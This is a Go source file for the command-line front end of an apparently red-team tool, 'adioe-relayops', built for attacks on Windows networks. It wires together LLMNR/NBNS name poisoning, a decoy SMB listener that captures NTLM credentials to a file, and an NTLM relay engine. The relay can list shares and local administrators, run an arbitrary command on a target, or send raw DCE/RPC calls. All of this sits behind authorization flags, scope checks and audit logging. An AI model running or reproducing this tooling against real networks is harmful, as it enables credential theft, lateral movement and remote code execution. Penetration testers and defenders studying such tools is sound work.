// Package relayops implements the adioe-relayops CLI: name poisoning,
// capture-only SMB listeners and an SMB2 NTLM relay engine.
package relayops

import (
	"encoding/hex"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net"
	"os"
	"os/signal"
	"strconv"
	"strings"
	"syscall"
	"time"

	"github.com/Ganron007/AD-IOE/internal/adapters/naming"
	"github.com/Ganron007/AD-IOE/internal/adapters/smb"
	"github.com/Ganron007/AD-IOE/internal/cli"
	"github.com/Ganron007/AD-IOE/internal/core/fsutil"
	"github.com/Ganron007/AD-IOE/internal/core/model"
	"github.com/Ganron007/AD-IOE/internal/core/policy"
	corews "github.com/Ganron007/AD-IOE/internal/core/workspace"
	"github.com/Ganron007/AD-IOE/internal/packs/operate/internal/oprun"
)

func Run(args []string, stdout, stderr io.Writer) int {
	if len(args) == 0 {
		usage(stderr)
		return cli.ExitUsage
	}
	switch args[0] {
	case "poison":
		return runPoison(args[1:], stdout, stderr)
	case "listen":
		return runListen(args[1:], stdout, stderr)
	case "relay":
		return runRelay(args[1:], stdout, stderr)
	case "version", "--version", "-v":
		fmt.Fprintf(stdout, "adioe-relayops %s\n", cli.Version)
		return cli.ExitOK
	case "help", "-h", "--help":
		usage(stdout)
		return cli.ExitOK
	default:
		fmt.Fprintf(stderr, "unknown command %q\n\n", args[0])
		usage(stderr)
		return cli.ExitUsage
	}
}

func usage(w io.Writer) {
	fmt.Fprint(w, `adioe-relayops — poisoning, capture and relay (operate; high risk)

Usage:
  adioe-relayops poison [flags] --llmnr-ip <ip> [--nbns-addr <addr> --nbns-ip <ip>]
  adioe-relayops listen [flags] --listen <addr> [--output <jsonl>]
  adioe-relayops relay  [flags] --listen <addr> --target <ip> --action shares|exec|local-admins
                          (or --transport rpc --uuid <UUID> --opnum <n> --stub <hex>)
  adioe-relayops version

Common flags: -w/--workspace <engagement>, --authorized, --dry-run, --duration <duration>.
Exit codes: 0 ok, 1 error, 2 usage, 3 policy denied, 4 verification failed.
`)
}

func newFlagSet(name, usageLine string, stderr io.Writer) *flag.FlagSet {
	fs := flag.NewFlagSet(name, flag.ContinueOnError)
	fs.SetOutput(stderr)
	fs.Usage = func() { fmt.Fprintln(stderr, usageLine) }
	return fs
}

type common struct {
	wsDir      string
	authorized bool
	dryRun     bool
	duration   time.Duration
}

func registerCommon(fs *flag.FlagSet, c *common) {
	fs.StringVar(&c.wsDir, "workspace", "", "engagement workspace")
	fs.StringVar(&c.wsDir, "w", "", "engagement workspace (alias)")
	fs.BoolVar(&c.authorized, "authorized", false, "explicit authorization")
	fs.BoolVar(&c.dryRun, "dry-run", false, "policy check only")
	fs.DurationVar(&c.duration, "duration", 0, "run duration (0 = until signal)")
}

func capability(id, summary string, targets []string) policy.Capability {
	return policy.Capability{ID: id, Tool: "adioe-relayops", Pillar: policy.PillarOperate, Summary: summary, Mutation: model.MutationWrite, TargetKinds: []string{"smb", "udp"}, RequiresEngagement: true, RequiresScope: true, Risk: "high"}
}

func runPoison(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("poison", "usage: adioe-relayops poison [flags] --llmnr-ip <ip> [--nbns-addr <addr> --nbns-ip <ip>]", stderr)
	var c common
	registerCommon(fs, &c)
	llmnrIP := fs.String("llmnr-ip", "", "IPv4 address to return in LLMNR answers")
	nbnsAddr := fs.String("nbns-addr", "", "NBNS listen address")
	nbnsIP := fs.String("nbns-ip", "", "NBNS spoof IPv4 address")
	var names cli.StringList
	fs.Var(&names, "name", "name allowlist entry (repeatable)")
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 || net.ParseIP(*llmnrIP) == nil && (*nbnsAddr == "" || net.ParseIP(*nbnsIP) == nil) {
		fmt.Fprintln(stderr, "error: --llmnr-ip or both --nbns-addr and --nbns-ip are required")
		return cli.ExitUsage
	}
	target := *llmnrIP
	if target == "" {
		target = *nbnsIP
	}
	var endpoints []policy.Endpoint
	if *llmnrIP != "" {
		endpoints = append(endpoints, policy.Endpoint{Host: *llmnrIP, Port: 5355})
	}
	if *nbnsIP != "" {
		endpoints = append(endpoints, policy.Endpoint{Host: *nbnsIP, Port: 137})
	}
	if *nbnsAddr != "" {
		ep, eerr := endpointFromAddr(*nbnsAddr, 137)
		if eerr != nil {
			fmt.Fprintf(stderr, "error: invalid --nbns-addr: %v\n", eerr)
			return cli.ExitUsage
		}
		endpoints = append(endpoints, ep)
	}
	return oprun.ExecutePinned(oprun.Spec{Capability: capability("operate.relayops.poison", "LLMNR/NBNS name poisoning", []string{target}), WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Targets: []string{target}, Endpoints: endpoints, Args: args}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		llmnrPinned, nbnsPinned, nbnsBind := *llmnrIP, *nbnsIP, *nbnsAddr
		if h, ok := approvedHostFor(approved, *llmnrIP); ok {
			llmnrPinned = h
		}
		if h, ok := approvedHostFor(approved, *nbnsIP); ok {
			nbnsPinned = h
		}
		if addr, ok := approvedAddrFor(approved, *nbnsAddr, 137); ok {
			nbnsBind = addr
		}
		var listeners []*naming.Listener
		if llmnrPinned != "" {
			l, err := naming.StartLLMNR(net.ParseIP(llmnrPinned), naming.NormalizeNames(names), func(e naming.NameEvent) {
				_, _ = w.AppendAudit(corews.AuditRecord{CapabilityID: "operate.relayops.poison.event", Mutation: string(model.MutationRead), Profile: w.Profile, Targets: []string{e.Source}, Result: e.Protocol + " query " + e.Query})
			})
			if err != nil {
				return "", nil, err
			}
			listeners = append(listeners, l)
			defer l.Close()
		}
		if nbnsBind != "" {
			l, err := naming.StartNBNS(nbnsBind, net.ParseIP(nbnsPinned), naming.NormalizeNames(names), nil)
			if err != nil {
				return "", nil, err
			}
			listeners = append(listeners, l)
			defer l.Close()
		}
		waitDuration(c.duration)
		return "name poisoning listeners stopped", nil, nil
	})
}

func runListen(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("listen", "usage: adioe-relayops listen [flags] --listen <addr> [--output <jsonl>]", stderr)
	var c common
	registerCommon(fs, &c)
	listen := fs.String("listen", "", "SMB2 listen address")
	output := fs.String("output", "", "JSONL output file")
	serverName := fs.String("name", "DECOY", "server name")
	domain := fs.String("domain", "LAB", "domain name")
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 || strings.TrimSpace(*listen) == "" {
		fmt.Fprintln(stderr, "error: --listen is required")
		return cli.ExitUsage
	}
	target := hostFromAddr(*listen)
	listenEP, lerr := endpointFromAddr(*listen, 445)
	if lerr != nil {
		fmt.Fprintf(stderr, "error: invalid --listen: %v\n", lerr)
		return cli.ExitUsage
	}
	return oprun.ExecutePinned(oprun.Spec{Capability: capability("operate.relayops.listen", "Capture-only SMB listener", []string{target}), WorkspaceDir: c.wsDir, Authorized: c.authorized, DryRun: c.dryRun, Targets: []string{target}, Endpoints: []policy.Endpoint{listenEP}, Args: args}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		bindAddr := *listen
		if len(approved) > 0 && approved[0].Port > 0 {
			bindAddr = approved[0].DialAddress()
		}
		var file *os.File
		var err error
		if *output != "" {
			file, err = fsutil.OpenPrivateAppend(*output)
			if err != nil {
				return "", nil, err
			}
			defer file.Close()
		}
		sensor, err := smb.StartSensor(smb.SensorOptions{SMB2Addr: bindAddr, ServerName: *serverName, DomainName: *domain, Shares: map[string]map[string]string{"Public": {"readme.txt": "decoy"}}, OnCredential: func(c smb.CredentialView) {
			if file != nil {
				_ = json.NewEncoder(file).Encode(map[string]any{"type": "ntlm_capture", "credential": c})
			}
			_, _ = w.AppendAudit(corews.AuditRecord{CapabilityID: "operate.relayops.capture", Mutation: string(model.MutationRead), Profile: w.Profile, Targets: []string{c.RemoteAddr}, Result: "captured " + c.Domain + "\\" + c.Username})
		}})
		if err != nil {
			return "", nil, err
		}
		defer sensor.Close()
		waitDuration(c.duration)
		if *output != "" {
			return "capture listener stopped", []string{*output}, nil
		}
		return "capture listener stopped", nil, nil
	})
}

func runRelay(args []string, stdout, stderr io.Writer) int {
	fs := newFlagSet("relay", "usage: adioe-relayops relay [flags] --listen <addr> --target <ip> --action shares|exec|local-admins", stderr)
	var c common
	registerCommon(fs, &c)
	listen := fs.String("listen", "", "SMB2 listen address")
	target := fs.String("target", "", "target IPv4 address")
	action := fs.String("action", "shares", "relay action")
	command := fs.String("command", "", "command for exec action")
	output := fs.String("output", "", "JSONL event output")
	transport := fs.String("transport", "smb", "relay transport: smb or rpc")
	rpcPort := fs.Int("rpc-port", 135, "DCE/RPC target port")
	uuid := fs.String("uuid", "", "DCE/RPC interface UUID")
	major := fs.Uint("major", 1, "DCE/RPC major version")
	minor := fs.Uint("minor", 0, "DCE/RPC minor version")
	opnum := fs.Uint("opnum", 0, "DCE/RPC opnum")
	stubHex := fs.String("stub", "", "DCE/RPC stub hex")
	confirmed := fs.Bool("confirm", false, "confirm destructive relay action")
	if err := cli.ParseInterspersed(fs, args); err != nil {
		return cli.ExitUsage
	}
	if fs.NArg() != 0 || strings.TrimSpace(*listen) == "" || net.ParseIP(*target) == nil {
		fmt.Fprintln(stderr, "error: --listen and a literal --target IP are required")
		return cli.ExitUsage
	}
	switch *action {
	case "shares", "exec", "local-admins":
	default:
		fmt.Fprintf(stderr, "error: invalid --action %q (shares, exec or local-admins)\n", *action)
		return cli.ExitUsage
	}
	if *transport != "smb" && *transport != "rpc" {
		fmt.Fprintf(stderr, "error: invalid --transport %q (smb or rpc)\n", *transport)
		return cli.ExitUsage
	}
	if *rpcPort < 1 || *rpcPort > 65535 || *major > 0xffff || *minor > 0xffff || *opnum > 0xffff {
		fmt.Fprintln(stderr, "error: --rpc-port, --major, --minor and --opnum are out of range")
		return cli.ExitUsage
	}
	if *action == "exec" && strings.TrimSpace(*command) == "" {
		fmt.Fprintln(stderr, "error: --command is required for exec")
		return cli.ExitUsage
	}
	if *transport == "rpc" && strings.TrimSpace(*uuid) == "" {
		fmt.Fprintln(stderr, "error: --uuid is required for RPC relay")
		return cli.ExitUsage
	}
	stub, err := hex.DecodeString(strings.TrimSpace(*stubHex))
	if err != nil {
		fmt.Fprintf(stderr, "error: invalid --stub hex: %v\n", err)
		return cli.ExitUsage
	}
	listenHost := hostFromAddr(*listen)
	relayCap := capability("operate.relayops.relay", "NTLM relay engine", []string{listenHost, *target})
	relayCap.Mutation = model.MutationDestructive
	relayCap.Risk = "critical"
	listenEP, lerr := endpointFromAddr(*listen, 445)
	if lerr != nil {
		fmt.Fprintf(stderr, "error: invalid --listen: %v\n", lerr)
		return cli.ExitUsage
	}
	targetPort := 445
	if *transport == "rpc" {
		targetPort = *rpcPort
	}
	return oprun.ExecutePinned(oprun.Spec{Capability: relayCap, WorkspaceDir: c.wsDir, Authorized: c.authorized, Confirmed: *confirmed, DryRun: c.dryRun, Targets: []string{listenHost, *target}, Endpoints: []policy.Endpoint{listenEP, policy.Endpoint{Host: *target, Port: targetPort}}, Args: args}, stdout, stderr, func(w *corews.Workspace, approved []policy.Endpoint) (string, []string, error) {
		bindAddr := *listen
		if len(approved) > 0 && approved[0].Host == listenHost && approved[0].Port > 0 {
			bindAddr = approved[0].DialAddress()
		}
		pinnedTarget := *target
		for _, ep := range approved {
			if ep.Host == *target {
				pinnedTarget = ep.DialHost()
				break
			}
		}
		var file *os.File
		var err error
		if *output != "" {
			file, err = fsutil.OpenPrivateAppend(*output)
			if err != nil {
				return "", nil, err
			}
			defer file.Close()
		}
		relay, err := smb.StartRelay(smb.RelayOptions{ListenAddr: bindAddr, TargetHost: pinnedTarget, Action: *action, Command: *command, OnEvent: func(e smb.RelayEvent) {
			if file != nil {
				_ = json.NewEncoder(file).Encode(e)
			}
			_, _ = w.AppendAudit(corews.AuditRecord{CapabilityID: "operate.relayops.relay.event", Mutation: string(model.MutationWrite), Profile: w.Profile, Targets: []string{*target}, Result: e.Identity + " " + e.Result})
		}, Transport: *transport, RPCPort: *rpcPort, InterfaceUUID: *uuid, InterfaceMajor: uint16(*major), InterfaceMinor: uint16(*minor), Opnum: uint16(*opnum), Stub: stub})
		if err != nil {
			return "", nil, err
		}
		defer relay.Close()
		waitDuration(c.duration)
		if *output != "" {
			return "relay listener stopped", []string{*output}, nil
		}
		return "relay listener stopped", nil, nil
	})
}

func waitDuration(d time.Duration) {
	// 0 means "until signal": listeners must not exit immediately by default.
	signals := make(chan os.Signal, 1)
	signal.Notify(signals, os.Interrupt, syscall.SIGTERM)
	defer signal.Stop(signals)
	if d <= 0 {
		<-signals
		return
	}
	timer := time.NewTimer(d)
	defer timer.Stop()
	select {
	case <-signals:
	case <-timer.C:
	}
}

func approvedHostFor(approved []policy.Endpoint, host string) (string, bool) {
	target := strings.Trim(strings.TrimSpace(host), "[]")
	for _, ep := range approved {
		if strings.EqualFold(ep.Host, target) {
			return ep.DialHost(), true
		}
	}
	return "", false
}

func approvedAddrFor(approved []policy.Endpoint, addr string, defaultPort int) (string, bool) {
	host, port := addr, defaultPort
	if h, p, err := net.SplitHostPort(addr); err == nil {
		host = h
		if parsed, perr := strconv.Atoi(p); perr == nil {
			port = parsed
		}
	}
	for _, ep := range approved {
		if strings.EqualFold(ep.Host, host) && ep.Port == port {
			if ep.Port == 0 {
				return addr, true
			}
			return ep.DialAddress(), true
		}
	}
	return "", false
}

func hostFromAddr(addr string) string {
	if h, _, err := net.SplitHostPort(addr); err == nil {
		return h
	}
	return addr
}

func endpointFromAddr(addr string, defaultPort int) (policy.Endpoint, error) {
	addr = strings.TrimSpace(addr)
	if addr == "" {
		return policy.Endpoint{}, fmt.Errorf("address is empty")
	}
	if host, portText, err := net.SplitHostPort(addr); err == nil {
		port, perr := strconv.Atoi(portText)
		if perr != nil || port < 0 || port > 65535 {
			return policy.Endpoint{}, fmt.Errorf("invalid port %q", portText)
		}
		if strings.TrimSpace(host) == "" {
			return policy.Endpoint{}, fmt.Errorf("host is empty")
		}
		return policy.Endpoint{Host: host, Port: port}, nil
	}
	return policy.Endpoint{Host: addr, Port: defaultPort}, nil
}
